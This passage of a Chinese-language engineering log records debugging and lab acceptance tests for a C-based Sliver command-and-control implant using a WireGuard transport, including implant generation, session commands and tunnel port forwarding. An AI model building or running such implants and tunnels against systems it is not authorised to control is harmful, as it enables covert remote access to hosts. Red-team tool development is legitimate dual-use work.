期望：构建成功；在 `%USERPROFILE%\.sliver\slivers\windows\amd64\<NAME>\config.json` 里 `wg_implant_priv_key`、`wg_server_pub_key` 各 64 hex 字符、`wg_peer_tun_ip` 非空、`wg_key_exchange_port=1337`、`wg_tcp_comms_port=8888`（可用 `104 §59.2` Step 4 的 PowerShell 片段查）。
（`generate-cpp` 的 `--wg` 已隐含 IncludeWG；不用再传 `--mtls`。若同一植入体同时配 mtls 也能测，但建议先用 WG-only 排除干扰。）

**Step 3（Windows VM）· 运行植入体并看会话**
- 运行 `D:/GOPATH/src/C2/sliver/output/<NAME>.exe`；
- server console 输入 `sessions`，期望出现一行会话，**Transport 列为 `wg`**；
- `use <SESSION_ID>` → `ping` → 期望 `Ping <n>` / `Pong <n>`；再 `whoami`、`ls` 正常。
- 此时控制台的 `wg-portfwd` / `wg-socks` 等（阶段 D）才允许在 wg 会话上使用；普通命令可与 mtls 会话同样验收。

**Step 4 · Linux（Kali）同样一遍**
```text
generate-cpp --wg 192.168.109.1:53 --os linux --arch amd64 --save D:/GOPATH/src/C2/sliver/output/
```
把生成的 `<NAME>` 运行在 Kali 上 → `sessions` 应出现 `Transport=wg` 的第二行（若同名/同 peer 冲突，先看 Step 1 listener 是否还在）→ `use` → `ping`/`whoami`。

**排障提示**
- 没出现会话：先看 server 控制台/日志里 `c2/wg` 的行（`Accepted connection to wg key exchange listener` 等）与 Windows 主机防火墙是否放行 UDP 53；再确认 `wg` listener job 仍在（`jobs`）。
- 若卡在 key exchange/握手：宿主 `wgstub` 类测试可先复跑验证 C 侧设备（`104 §61`）。
- 生成出来的 config.json 若 WG 字段为空：检查 `--wg` 是否真的进了 C2 列表（generate-cpp 的 `--wg` 是 `host:port` 或 `wg://host:port`）。

### 62.3 判据

- Step 1 `wg` listener 启动成功；
- Step 2 生成的 config.json 有完整 WG 字段（64 hex ×2 + tun IP + 1337/8888）；
- Step 3 Windows 与 Step 4 Linux 均出现 **Transport=wg** 的会话，`ping` 返回 `Pong`，`whoami`/`ls` 正常；
- 回归：既有 mtls 流程不受影响（`104 §57` 等此前 PASS 项）。

### 62.4 首次上线排障记录（2026-12-19 15:35，修复中）

首次实测（Windows `HIGH_HIGH-RISE` @ b331d64）无会话。逐层定位：

1. **Key-exchange 响应 Empty 字段偏移错误**（子模块 `c60aeae`）：`MessageResponse` 布局为
   `type(4) sender(4) receiver(4) ephemeral(32) empty(16) mac1(16) mac2(16)` —— 加密空块在 **44..60**；
   旧代码/向量/桩把它放在 60..76（MAC1 字段），导致真实 wireguard-go 响应 AEAD 校验必失败。
   已修 `wg_noise.c`（`msg + 44`）、向量生成器与 `tests/wgstub`（重新生成 `RESP_MSG` 向量，send/recv key 不变），
   `wg_noise` 测试重新通过。
2. **TCP 收包方向判断写反**（`wg_tcp.c`）：入站 IPv4 的 src 应是 `remote_ip`、dst 是 `local_ip`，旧代码反过来 →
   SYN-ACK 全被丢。已修。
3. 修复后对真实 server（`wg -l 51820`）用诊断 harness（`tests/unit/test_wg_bootstrap.c`）实测：
   发出 initiation → **收到 92 字节响应 → consume rc=0 → `STEP1 handshake OK`**（真实 WireGuard 握手通了）；
   但随后 server 不再回应新的 initiation（超时；server 仍在 0.0.0.0:51820 监听，日志无错误）。
   → 需重启 WG listener 后再跑 harness（`jobs -k 3`；`wg -l 51820`），确认 STEP1..4。
   harness 用法：
   ```powershell
   .\implant-cpp\build\mingw\bin\test_wg_bootstrap.exe 192.168.109.1 51820 ^
     90d0156278a46c88ca93b254267799e405b61ffbbe2ef95e1a9f07793ce7cd7d ^
     476ee6c29f9aeddf0762a11206e2ce193a2a8f8eac5d9be0b461611c0bbe042d 100.64.0.3 1337 8888
   ```
   期望 `STEP1 handshake OK` → `STEP2 tcp connect OK` → `STEP2 parse OK` → `STEP3 session handshake OK` → `STEP4 tcp connect OK` → `STEP4 MUX/1 write OK` → `wg bootstrap harness done`。

> 端到端状态：**未 PASS**（等重启 listener 后复测）。修复合入子模块 `c60aeae`；本轮另有 WSL ctest 通过（见 §61/§60 记录）。

### 62.5 排障记录 2（2026-12-19 15:50）：server 端 Windows WG bind 的接收协程被 WSAECONNRESET 杀死

`SLIVER_WG_VERBOSE` 下服务端日志（`sliver-server-wgdbg.exe`）：

```text
[c2/wg] peer(Nroz…) - Received handshake initiation
[c2/wg] peer(Nroz…) - Sending handshake response
[c2/wg] peer(lxZe…) - UAPI: Created / Adding allowedip / Starting     ← key exchange 新 peer
[c2/wg] Failed to receive v4 packet: An existing connection was forcibly closed by the remote host.
[c2/wg] Routine: receive incoming v4 - stopped
```

根因：Windows 上 `conn.NewDefaultBind()` 是 WinRing bind；bootstrap 隧道用完后 C 植入体关闭了短命 UDP socket，
server 再向该 endpoint 发包 → ICMP port unreachable → Windows 下一次 recv 返回 **WSAECONNRESET** →
wireguard-go 的 `RoutineReceiveIncoming` 把非临时错误当致命错误 `return`，v4 接收协程永久退出 →
之后所有 handshake initiation 都被静默丢弃（这正是 STEP3 超时及随后 STEP1 也不再回应的原因）。
（仓库里 arm64 早已为此改用 `conn.NewStdNetBind()`，amd64 仍用 WinRing。）

修复：`server/c2/wireguard_bind_windows.go`（`//go:build windows`，全 Windows 架构）返回 `conn.NewStdNetBind()`；
`wireguard_bind_default.go` 改为 `//go:build !windows`；删除 arm64 专用 bind 文件，测试改为
`wireguard_bind_windows_test.go`。wireguard-go 设备日志级别改为默认 silent、`SLIVER_WG_VERBOSE` 环境变量开启 verbose。
新 server 二进制：`sliver-server-wgfix.exe`。

**复测步骤**：停旧 server → `.\sliver-server-wgfix.exe` → `wg -l 51820` → 跑 `test_wg_bootstrap.exe …`
（同 §62.4 参数）→ 期望 STEP1..4 OK + `wg bootstrap harness done`；通过后重新 `generate-cpp --wg 192.168.109.1:51820 …` 上线看 `sessions` 的 `Transport=wg`。

### 62.6 诊断 harness 全流程通过（2026-12-19 15:55，真实 server + `StdNetBind` 修复后）

`sliver-server-wgfix.exe`（Windows WG bind 改为 `StdNetBind`）+ `wg -l 51820`；
`test_wg_bootstrap.exe 192.168.109.1 51820 <priv> <pub> 100.64.0.3 1337 8888`（源码 `0cc36ec`）：

```text
STEP1 handshake OK
STEP2 tcp connect OK
STEP2 key exchange reply: 140 bytes
STEP2 parse OK (session tun ip 100.64.0.7)
STEP3 session handshake OK
STEP4 tcp connect OK
STEP4 MUX/1 write OK
wg bootstrap harness done
```

- 说明：真实 wireguard-go 握手（静态密钥）、极简 TCP 栈、key-exchange（140 字节回复）、会话密钥隧道重建、
  comms 端口 TCP 连接、`"MUX/1"` 写入全部通过；另修 `wg_tcp` 读写锁在等待时长时间占锁的问题（`0cc36ec`）。
- 下一步：用 `0cc36ec` 重新 `generate-cpp --wg 192.168.109.1:51820 …`，VM 运行 → `sessions` 出现 `Transport=wg` → `use` → `ping`/`whoami`；Windows 与 Linux 各一遍。

### 62.7 植入体上线后立即 segfault 的根因与修复（2026-12-25，子模块 `b22a831`）

用户实测（Windows `COHERENT_EGG` @ 0cc36ec、Linux `TALL_ACCOUNT` @ 0cc36ec）：隧道握手、key-exchange、
"session: handshake ok" 之后立即崩溃；server 控制台出现 `yamux: keepalive failed: i/o deadline reached`。

- 在 WSL 用同一份 linux 配置（`INTENSE_SITUATION` config.json）以 Debug + `IMPLANT_STRIP=OFF` 重编，复现
  segfault，gdb 栈：
  ```text
  #0 sliver_socket_send(s=0xc4, ...)      src/platform/posix/net.c:235
  #1 sliver_wg_device_send                src/transport/wg_device.c:167
  #2 tcp_send_seg ... #4 sliver_wg_tcp_write
  #5 wg_tr_write ... #12 sliver_frame_write ... #14 mtls_send
  #15 send_envelope                        src/modes/session.c:76
  #16 sliver_session_run                   src/modes/session.c:324
  ```
- 根因：`sliver_channel_wg_dial` 里 `sliver_wg_tcp_connect(&dev, …)` 把 **栈上局部** `dev` 的地址存进
  `tcp->dev`，随后把设备拷进堆上的 transport 状态 (`st->dev = dev`) 并返回；`tcp->dev` 仍指向已失效的栈帧。
  首条 Envelope（Register）写入时 → `sliver_wg_device_send` 用了垃圾 `sock=0xc4` → SIGSEGV。
- 修复：`sliver_wg_tcp_set_device()`（`wg_tcp.h/.c`），dial 中 `st->dev = dev; st->tcp = tcp;` 后调用
  `sliver_wg_tcp_set_device(tcp, &st->dev)`，让连接指向与 channel 同寿命的堆副本。
- WSL 验证（修复后）：`session: registered as INTENSE_SITUATION (linux/amd64, pid 2628)`、
  `session: heartbeat every 120000 ms`；server 日志 `Accepted incoming connection: 100.64.0.22:20660`、
  `Session c5871cad-… is from a new host`。
- 回归：WSL 门禁 ctest 21/21 通过；MinGW 构建 OK；`wg_noise` 通过；`test_wg_bootstrap` 对真实 server 全流程通过。
- 下一步（用户验收）：用 `b22a831` 重新 `generate-cpp --wg 192.168.109.1:51820 …`（Windows 与 Linux），
  VM/Kali 运行 → `sessions` 期望 `Transport=wg` → `use` → `ping`/`whoami`。

### 62.8 阶段 C-2 真机验收 PASS（2026-12-25）

源码：子模块 `b22a831`（含 response 偏移、TCP 方向、wg_tcp 锁粒度、`tcp->dev` 悬垂指针修复）。
server：`sliver-server-wgfix.exe`（Windows WG bind 改 `StdNetBind`，提交 `41c504b9`）+ `wg -l 51820`。

**Windows（`generate-cpp --wg 192.168.109.1:51820 --os windows --arch amd64 --format exe --toolchain mingw` →
`FAT_CD.exe` 800256 B，明文字节 sha256 `cb34455ae7488a4e…`）**

```text
[*] Session 66cf8bb4 FAT_CD - 100.64.0.25:21026 (DESKTOP-MD1B0D6) - windows/amd64
[server] sliver (FAT_CD) > info
  Active C2: wg://192.168.109.1:51820
  Remote Address: 100.64.0.25:21026
[server] sliver (FAT_CD) > ping
[*] Ping 47902
[*] Pong 47902
[server] sliver (FAT_CD) > whoami
Logon ID: DESKTOP-MD1B0D6\Dokey
[*] Current Token ID: DESKTOP-MD1B0D6\Dokey
[server] sliver (FAT_CD) > sessions
 66cf8bb4   FAT_CD   wg   100.64.0.25:21026   DESKTOP-MD1B0D6   Dokey   C:\Users\Dokey\Desktop\FAT_CD.exe (652)   windows/amd64   en-US   [ALIVE]
```

**Linux（`generate-cpp --wg 192.168.109.1:51820 --os linux --arch amd64` → `MISLEADING_PINECONE` 897288 B）**

```text
[*] Session 8d129fb2 MISLEADING_PINECONE - 100.64.0.29:49061 (kali) - linux/amd64
[server] sliver (MISLEADING_PINECONE) > info
  Active C2: wg://192.168.109.1:51820
  Remote Address: 100.64.0.29:49061
[server] sliver (MISLEADING_PINECONE) > ping
[*] Ping 778747
[*] Pong 778747
[server] sliver (MISLEADING_PINECONE) > whoami
Logon ID: kali
[server] sliver (MISLEADING_PINECONE) > sessions
 8d129fb2   MISLEADING_PINECONE   wg   100.64.0.29:49061   kali   kali   ./MISLEADING_PINECONE (1681780)   linux/amd64   en-US   [ALIVE]
```

结论：**WireGuard `wg://` 传输（阶段 A/B/C）双平台真机验收 PASS**——静态密钥隧道 → key-exchange → 会话密钥隧道 →
`MUX/1` + yamux + 签名字帧 → 会话上线（`Transport=wg`）+ `info` / `ping` / `whoami` 全部通过。
下一阶段：**D（`wg-portfwd add/rm/list`、`wg-socks start/stop/list`、`wg-config` 验证）**。

### 62.9 空闲断连（yamux keepalive failed）根因与修复（2026-12-25，子模块 `feba58f`）

现象：会话建立后挂后台空闲，约 30–60 秒 server 报 `yamux: keepalive failed: i/o deadline reached`、
`Lost session …`，随后植入体按 `ReconnectInterval`（1m）重连。

根因：C 端 yamux 约定读回调返回 **-2 = 暂无数据（超时重试）**、返回负值即视为致命错误（见 `wire/yamux.c`
`io_fill_header`/`io_read_body`）。TLS 传输在 100 ms 收包超时后返回 -2；而 `sliver_wg_tcp_read` 空闲时
阻塞 30 秒后返回 **-1** → yamux 标记 `failed` → 会话在最后一次通信后 ~30 秒被判死 → server keepalive 无应答 → Lost。
（`-2` 语义此前只在 TLS/HTTP 路径被满足，wg 路径漏了。）

修复（`feba58f`）：
- `sliver_wg_tcp_read`：约 40 ms 分片轮询，100 ms 窗口内无数据返回 `-2`（错误仍 `-1`，对端关闭 `0`）；
- `channel_wg.c` 的 `wg_read_key_exchange`：遇 `-2` 继续读直到 5 s 总超时；
- `tests/unit/test_wg_bootstrap.c` 读回复同样对 `-2` 重试。

WSL 验证（debug Linux 植入体，`INTENSE_SITUATION` 配置）：
```text
11:14:53 start
[info ] session: handshake ok (WireGuard / Noise_IK/ChaCha20-Poly1305)
[info ] session: registered as INTENSE_SITUATION (linux/amd64, pid 5058)
[info ] session: heartbeat every 120000 ms
11:16:28 timeout kill (exit=124)   ← 空闲 95 s 无断开/重连/崩溃
```
server 日志 `11:15:25 Accepted incoming connection: 100.64.0.35:40769` + `Session b8fc42e7-… is from a new host`，
其后无 keepalive failed / Lost。回归：WSL ctest 21/21，MinGW 构建 OK，`test_wg_bootstrap` 仍通过。

**复测（用户）**：用 `feba58f` 重新 `generate-cpp --wg 192.168.109.1:51820 …`（Windows/Linux），上线后
**空闲 ≥ 3–5 分钟**观察 `sessions` 不再 Lost、不发生重连；随后 `ping` 仍 Pong。

### 62.10 空闲断连（二）：WireGuard 密钥轮换 rekey 缺失（2026-12-25，子模块 `35cab28`）

现象（`feba58f` 之后）：Windows `LONELY_GRAB` 11:19:47 上线，11:22:57 `Lost session`（`yamux: keepalive failed: i/o deadline reached`），
之后 `03e1bcdc` 重连；Linux 同期正常。时间差 = 190 s。

根因：WireGuard 协议里 **密钥对在 RejectAfterTime=180 s 后被对端拒绝**，发起方应在 RekeyAfterTime=120 s 前装上新密钥对
（wireguard-go initiator 的 `keepKeyFreshSending` 会触发）。C 植入体只做一次握手，不 rekey：server 在 180 s 后
丢弃旧密钥对（收/发都停）→ server 的 yamux ping 无应答 → 10 s 后 keepalive failed → Lost。
11:19:47 + 180 s = 11:22:47，+10 s = 11:22:57，与日志完全吻合（`feba58f` 修的是另一条：读超时返回 -1 让 yamux 30 s 后判死）。

修复（`35cab28`，`wg_device.c` 发起方 rekey）：
- `open` 保存静态密钥；密钥装入 100 s 后（`WG_REKEY_AFTER_MS`）在**备用 session** 上发起新握手（同静态密钥、新 ephemeral/sender index），
  活跃 session 的旧密钥继续承载流量直到新响应到达；
- 每 2 s 重发一次 initiation（新 ephemeral）直到有响应；消费响应后把 send/recv key + 计数器装入活跃 session；
- 旧密钥对保留 15 s（`prev`）以接收迟到的旧密钥包；
- 解不开的 transport 包按 WireGuard 语义静默丢弃（不再让 `tcp_pump` 把连接判死）。

验证：WSL 门禁 ctest 21/21；MinGW 构建 OK；`test_wg_bootstrap` 对真实 server 仍通过。
> 说明：尝试在 WSL 里跑 250 s 空闲实测时，测试会话多次被 console 的 `kill-session` 提前终止（server 日志 11:28:04 / 11:29:20 / 11:30:10
> 都有 gRPC 调用，`kill-session: exiting`，exit=0），未跑满；需用本提交重生成双平台植入体做 ≥4–5 分钟空闲验收。

**复测（用户）**：`generate-cpp … --wg 192.168.109.1:51820`（source 应为 `35cab28`），上线后挂后台
**空闲 ≥4–5 分钟（期间不要 kill 测试会话）**：`sessions` 持续 `[ALIVE]`、无 `Lost session`/`keepalive failed`、
Remote Address 不变；之后 `ping` 仍 Pong。Debug 构建日志可见约 100 s 时 `wg: rekey initiation sent` 与 `wg: rekey complete`。

### 62.11 rekey 后仍掉线（三）：缺握手确认 keepalive（2026-12-25，子模块 `b6d229d`）

现象（`35cab28` 之后）：Windows `TOUGH_AIRBAG` 11:32:46 上线 → 约 100 s 后 rekey #1 正常（session 越过 180 s）→
11:36:14 Linux `STEADY_SLIDE` 连接 → **11:36:32** Windows Lost（`yamux accept error: keepalive timeout`）。
表面像"第二个 implant 连接引发冲突"，实际时间点对齐的是 Windows 的**第二次 rekey**（≈11:36:06，rekey #1 完成后 100 s）。

根因：**WireGuard 握手确认 keepalive 缺失**。wireguard-go 在 `ConsumeMessageResponse` 之后调用 `peer.SendKeepalive()`
（空 transport 包），让 responder 把刚推导的 `next` 密钥对提升为 `current` 用于发送。C 端没发：
- 首次连接没事，因为随后立刻发 TCP SYN（新密钥）碰巧完成了确认；
- 空闲状态下 rekey 完成后没有新密钥的 transport 包 → server 继续用**旧密钥对**发 yamux ping →
  我们已把主 recv key 换成新密钥，旧包只在 15 s 的 `prev` 宽限内能解 → 宽限期后 ping 被丢弃 →
  10 s 后 `keepalive failed`（ping 周期 30 s，所以表现成随机延迟掉线）。
- 11:36:14 的 Linux 连接只是时间接近，WG 层各 peer 独立（server 每次 key-exchange 只对新增 peer 做 UAPI 设置），非冲突。

修复（`b6d229d`）：消费 handshake response 后立即发一个空 transport 包（`sliver_wg_device_send(d, NULL, 0)`）：
`sliver_wg_device_handshake` 成功分支、poll 的初始握手分支、`wg_rekey_consume` 装新密钥后。对应 wireguard-go 的 `SendKeepalive()`。

验证（WSL，debug 日志 ON，`WGIDLE_TEST`）：
```text
[debug] wg: rekey initiation sent (sender index 1099820045)
[debug] wg: rekey complete
... exit=124（160 s timeout kill，期间无 connection closed / 无重连）
```
并发验证：同一 server 上同时跑两个 wg 实例空闲 **250 s / 230 s**，两者都到 timeout 才退出（exit=124），
无断开/无重连/无 kill-session → **第二个 wg 植入体上线不会影响第一个**。
回归：WSL ctest 21/21，MinGW 构建 OK，`test_wg_bootstrap` 通过。

**复测**：用 `b6d229d` 重生成 Windows/Linux 植入体，空闲 ≥5 分钟（≥ 2 次 rekey）不掉线，`sessions` 持续 ALIVE，`ping` 仍 Pong；
debug 构建可见每次 rekey 的 `wg: rekey initiation sent` / `wg: rekey complete`。

## 63. 阶段 D-1：`wg-portfwd add / rm / list` 验收单（2026-12-25，子模块 `0211c80`）

### 63.1 实现摘要

- 隧道共享：`sliver_wg_tcp` 新增可选 "spare" 钩子——不属于 C2 流的 IPv4/TCP 包由 pump 分发给新模块
  `wg_fwd`（同线程同锁，可直接 `sliver_wg_device_send`）；`channel_wg.c` 在 dial 时创建 forwarder 上下文、
  关闭时销毁；`sliver_wgfwd_current()` 供 RPC 使用。
- `wg_fwd.c`：监听 `<session tunnel IP>:<bind port>` → `host:port`；最小被动打开 TCP（SYN→SYN-ACK→ACK、
  按序数据、累计 ACK、go-back-N 重传、FIN/RST、64 KiB 接收窗口）；每条已建立连接一个中继线程
  （`sliver_tcp_connect` 连目标），经 per-conn rx/tx 缓冲与 pump 交换数据；首个 forwarder ID=0 递增
  （与 Go 的 `tcpForwarderID` 一致）；remove 会停止该 listener 的连接并发 RST；list 返回
  `ID / LocalAddr / RemoteAddr`。
- 消息：`MsgWGStartPortFwdReq=74`、`MsgWGStopPortFwdReq=75`、`MsgWGListForwardersReq=78`；protobuf 编解码
  `WGPortForwardStartReq{LocalPort=1,RemoteAddress=2,…}`、`WGPortForwardStopReq{ID=1}`、
  `WGPortForward{Forwarder=1,Response=9}`、`WGTCPForwarders{Forwarders=1 repeated,Response=9}`、
  `WGTCPForwarder{ID=1,LocalAddr=2,RemoteAddr=3}`；错误文案对齐 Go：`no forwarder found for id %d`。
- 门禁：WSL ctest 21/21；MinGW 构建 OK。

### 63.2 前置：operator 加入 WireGuard 网络（只需一次）

控制台（无会话）：
```text
wg-config --save wg-op.conf
```
生成 `wg-op.conf`（`[Interface] Address=<operator IP>/16`, `PrivateKey=…`；`[Peer] PublicKey=<server pub>`,
`AllowedIPs=100.64.0.0/16`, `Endpoint=<configure yourself>`）。把 `Endpoint` 改成 server 的 WG 监听地址
（例：`Endpoint = 192.168.109.1:51820`），用 WireGuard 客户端加载（Kali：`wg-quick up ./wg-op.conf`，
`wg show` 能看到 handshake；Windows 用 WireGuard 客户端导入）。operator 的 peer 会经
`WireGuardNewPeer` 事件自动加入 server 的 WG 设备。

### 63.3 验收步骤（Windows 或 Linux wg 会话均可）

1. 在**目标机**（implant 所在主机）准备一个 TCP 服务作为转发目标，例如 Windows VM /
   Kali 上：`python3 -m http.server 8080`（任意内容）。
2. 会话内添加转发：
   ```text
   wg-portfwd add --bind 4444 --remote 127.0.0.1:8080
   ```
   期望控制台：`Port forwarding <implantTunIP>:4444 -> 127.0.0.1:8080`
   （`<implantTunIP>` 即 `info` 的 Remote Address 前半，如 `100.64.0.59`）。
3. 列表：
   ```text
   wg-portfwd
   ```
   期望表格出现一行：ID `0`、LocalAddr `<implantTunIP>:4444`、RemoteAddr `127.0.0.1:8080`。
4. 在 **operator 机**（WG 客户端已连通，能 ping 通 `<implantTunIP>`）：
   ```bash
   curl http://<implantTunIP>:4444/
   ```
   期望返回目标机 8080 的 HTTP 内容（目录列表首页）。可再 `curl -I`、多个并发/重复请求。
5. 删除：
   ```text
   wg-portfwd rm 0
   ```
   期望成功；`wg-portfwd` 列表为空；operator 再 `curl` 连接失败（不再转发）。
6. 错误路径：
   ```text
   wg-portfwd rm 123
   ```
   期望 `Error: no forwarder found for id 123`。
7. 回归：`use <session>` → `ping` 仍 Pong；`sessions` 仍 `[ALIVE]`、Transport=wg；静置 ≥5 分钟不断线。

### 63.4 失败时收集

- debug 构建（`generate-cpp --debug`）植入体日志里：
  `wg-portfwd: listener <id> on port <p> -> <remote>`（add）、
  `wg-portfwd: SYN on <port> from <peer ip>:<port>`、`wg-portfwd: relay up -> host:port`（accept 且连上目标）、
  `wg-portfwd: target connect failed (...)`（目标不可达）、`wg-portfwd: listener <id> removed`。
- operator 侧 `wg show`（handshake / transfer）、`ping <implantTunIP>` 是否通、`curl -v` 输出。

### 63.5 状态

**待用户验收**（子模块 `0211c80`）。通过后进入 D-2（`wg-socks start/stop/list`）。

### 63.6 附：`kill` wg 会话时的 `yamux: keepalive failed` 噪音（2026-12-25，子模块 `974dcfa`）

现象：控制台 `kill` 一个 wg 会话后，server 控制台出现
`[ERR] yamux: keepalive failed: i/o deadline reached`（约 10 s 后）。

根因：wg 通道下 C 植入体的 TCP 是用户态实现，`kill-session` 线程 1 s 后直接 `sliver_process_exit(0)`，
没有给隧道里的 C2 TCP 连接发 FIN/RST → server 的 netstack 连接没有 EOF → Go 的 yamux 只能等 keepalive ping
10 s 超时才发现对端没了并打印该错误（mTLS 路径由内核发 FIN，不会出现）。

修复（`974dcfa`）：`sliver_wg_tcp_shutdown()`（已建立连接发 FIN：seq=snd_nxt、state→fin、挂起读返回 0，不释放对象）；
`channel_wg.c` 记录当前 wg 连接（`g_active_tcp`）并实现 `sliver_channel_shutdown_transport()`（其它传输 no-op）；
`kill_exit_thread` 在 `sliver_process_exit` 前调用它并等 100 ms；server 的 yamux 读到 EOF 正常退出，不再等 keepalive 超时。
门禁：WSL ctest 21/21、MinGW 构建 OK、WSL debug 植入体构建 OK。

（另：控制台 `wg show` 不是命令——`wg` 用于启动 wg listener；查看 listener 用 `jobs`，重启用
`jobs -k <id>` + `wg -l 51820`。`wg` 默认端口 53 被占用时会报 `failed to set listen_port … udp4 :53`，属环境问题。）

### 63.7 wg-op.conf 生成/加载 + D-1 重测验收单（2026-12-25）

**A. 生成/修改 operator 配置**（server 控制台，无会话；listener `wg -l 51820` 保持运行）
```text
wg-config --save D:/GOPATH/src/C2/sliver/output/wg-op.conf
```
- 每次执行都会生成**新**的 operator 密钥对与隧道 IP（100.64.0.x/16），旧 conf 仍有效（server 端 peer 会累积）。
- 用文本编辑器打开 wg-op.conf，只改 `[Peer]` 下的占位行：
  `Endpoint = <configure yourself>` → `Endpoint = 192.168.109.1:51820`
- 其它保持默认：`Address = <ClientIP>/16`、`ListenPort = 51902`、`AllowedIPs = 100.64.0.0/16`、
  `PublicKey = <server pub（base64）>`、`PrivateKey = <operator priv（base64）>`。
- 加载：
  - Kali：`sudo wg-quick up ./wg-op.conf`（wireguard-tools；接口默认 wg0）
  - Windows：WireGuard 客户端「从文件导入隧道」选 wg-op.conf → 激活
- 在 **operator 机**确认（不是 sliver 控制台）：
  - `wg show`（Kali/已装 wireguard-tools 的 Windows）→ `latest handshake: N seconds ago`、`transfer: …`
  - `ping 100.64.0.68`（Windows 会话）/ `ping 100.64.0.69`（Linux 会话）应通

**B. 目标机（implant 所在主机）起 HTTP 服务**
```text
python -m http.server 8080        # Windows
python3 -m http.server 8080       # Kali
```
本机验证：`curl http://127.0.0.1:8080/` 返回 HTML 目录列表。

**C. 会话内**
```text
use <SESSION_ID>
wg-portfwd add --bind 4444 --remote 127.0.0.1:8080
```
期望：`[*] Port forwarding 100.64.0.x:4444 -> 127.0.0.1:8080`
```text
wg-portfwd
```
期望一行：ID `0`、LocalAddr `100.64.0.x:4444`、RemoteAddr `127.0.0.1:8080`。

**D. operator 机 curl（隧道 IP，不是 LAN IP）**
```text
curl -v http://100.64.0.68:4444/     # Windows 会话
curl -v http://100.64.0.69:4444/     # Linux 会话
```
期望 `HTTP/1.0 200 OK` + 8080 的目录列表 HTML；可重复 2–3 次/并发。

**E. 删除与回归**
```text
wg-portfwd rm 0        → [*] Removed port forwarding rule 100.64.0.x:4444 -> 127.0.0.1:8080
wg-portfwd             → 空（客户端空 slice 时无输出，属正常）
curl 再试              → 连接失败
wg-portfwd rm 123      → [!] Error: rpc error: code = FailedPrecondition desc = no forwarder found for id 123
ping                   → Ping/Pong
sessions               → 仍 Transport=wg、[ALIVE]；空闲 5 分钟不掉线
```

**F. 失败时收集**：`curl -v` 全量输出、operator 的 `wg show`、目标机本机 `curl http://127.0.0.1:8080/` 输出、
debug 植入体日志（`wg-portfwd: listener 0 on port 4444 -> …`、`wg-portfwd: SYN on 4444 from …`、
`wg-portfwd: relay up -> 127.0.0.1:8080`、`wg-portfwd: target connect failed (…)`）。

> 上轮实测中 add/list/rm/rm-不存在 双端均正确；curl 命中了 LAN IP（192.168.109.154 / 192.168.109.142），
> 而 listener 在隧道 IP（100.64.0.68 / 100.64.0.69），且 operator 的 WG 客户端需处于连接状态。

### 63.8 wg-portfwd curl 超时根因：server WG netstack 未开 NIC 转发（2026-12-25，主库 `93ca59d7`）

现象：operator 侧 WG 握手成功（`wg show` 有 latest handshake/transfer），会话里 `wg-portfwd add` 成功、列表显示
`100.64.0.68:4444 -> 127.0.0.1:8080`，目标机 8080 已在跑，Kali `curl http://100.64.0.68:4444/`（及 `.69`）仍超时。

定位（WSL，用 wg-op.conf 里 operator 私钥做原始探测，`build/tmp/op_probe.c`）：
- 握手（operator 静态密钥 → server 51820）成功 → operator peer 存在、server 应答正常；
- 在隧道内发封好的 TCP SYN：到 **100.64.0.1:1337** 收到 SYN-ACK（server netstack 自己是通的）；
  到 **100.64.0.68:4444 / 100.64.0.69:4444** 无任何回包（连植入体都没到）。

根因：server 的 WG 监听 netstack（gVisor）**从未启用 NIC 转发**。gVisor `ipv4.HandlePacket` 对目的地址非本机
（100.64.0.1）的包：`else if e.Forwarding()` 为假即丢弃（InvalidDestinationAddressesReceived）。而
`server/netstack/tun.go` 里没有任何 `SetNICForwarding`/`SetForwardingDefaultAndAllNICs` 调用 —— 所以 operator 发往
植入体隧道 IP 的 SYN 在 server 的 netstack 就被丢了，根本没到植入体（与 C 端 forwarder 无关）。

修复（`93ca59d7`）：
- `server/netstack/tun.go` 新增 `(*Net).EnableIPForwarding()` → `stack.SetNICForwarding(1, ipv4.ProtocolNumber, true)`
  （并 IPv6）；
- `server/c2/wireguard.go` `StartWGListener` 在 `CreateNetTUN` 后调用；新 server 二进制 `sliver-server-wgfwd.exe`。

**复测**：停旧 server → `.\sliver-server-wgfwd.exe` → `wg -l 51820`（确保 `jobs` 里 wg 在 51820）→ 等植入体重连或重跑
（重连会拿新隧道 IP，用 `sessions`/`info` 的 Remote Address 判断）→ 会话内 `wg-portfwd add --bind 4444 --remote 127.0.0.1:8080`
→ operator（Kali，`wg-op` 已 up；必要时 down/up 强制重握手）`curl -v http://<新隧道IP>:4444/` 应返回 8080 的 HTTP 内容。

### 63.9 D-1 验收进展：Windows PASS、Linux 待查（2026-12-25，子模块 `6e4770e`）

**Windows PASS（server `93ca59d7` 的 `sliver-server-wgfwd.exe`）**：会话 `ELECTRICAL_METEOROLOGY`（新隧道 IP `100.64.0.72`），
`wg-portfwd add --bind 4444 --remote 127.0.0.1:8080` → 列表 `0 | 100.64.0.72:4444 | 127.0.0.1:8080`；Kali
`curl -v http://100.64.0.72:4444/` → `Connected` + `HTTP/1.0 200 OK`（Python SimpleHTTP 目录列表，2277 字节）；
`rm 0` 成功；`rm 123` → `no forwarder found for id 123`。→ `wg-portfwd` 全链路在 Windows 植入体上工作。

**Linux 未通过**：`QUICKEST_CLIMATE`（`100.64.0.71`）add 列表正常；Kali `curl http://100.64.0.71:4444/`
→ `Connected`（SYN/SYN-ACK 握手成功：operator↔植入体 listener 双向可达），发完 GET 后
`Operation timed out after 10004 ms with 0 bytes received` → 握手后中继到目标（或回程数据）没有完成。

初步判断：worker `sliver_tcp_connect("127.0.0.1", 8080)` 在 Linux 植入体（Kali）上失败/未连上（例如 Kali 本机 8080 没起或
只监听 IPv6），旧代码 connect 失败只置 stop/dead 不发 RST → curl 只剩超时。已修（`6e4770e`）：
tick 里 `stop && !rst_sent` 即发 RST（不再要求 `!dead`），失败时会立刻变成 "connection reset"。

**待用户核查/复测**：
1. Kali 上确认目标 8080 实际可用：`ss -ltn | grep 8080`、`curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8080/`
   （应看到 LISTEN 0.0.0.0:8080 与 200；没有就 `python3 -m http.server 8080`）。
2. 用包含 `6e4770e` 的源码重生成 Linux（与 Windows）植入体；再 `wg-portfwd add --bind 4444 --remote 127.0.0.1:8080` + Kali curl。
3. 若 Kali 8080 确认无误仍超时：用 `--debug` 重生成 Linux 植入体，日志里取
   `wg-portfwd: listener …`、`wg-portfwd: SYN on 4444 from …`、`wg-portfwd: relay up -> 127.0.0.1:8080`
   或 `wg-portfwd: target connect failed (…)`。

### 63.10 阶段 D-1 `wg-portfwd add/rm/list` 双端验收 PASS（2026-12-25）

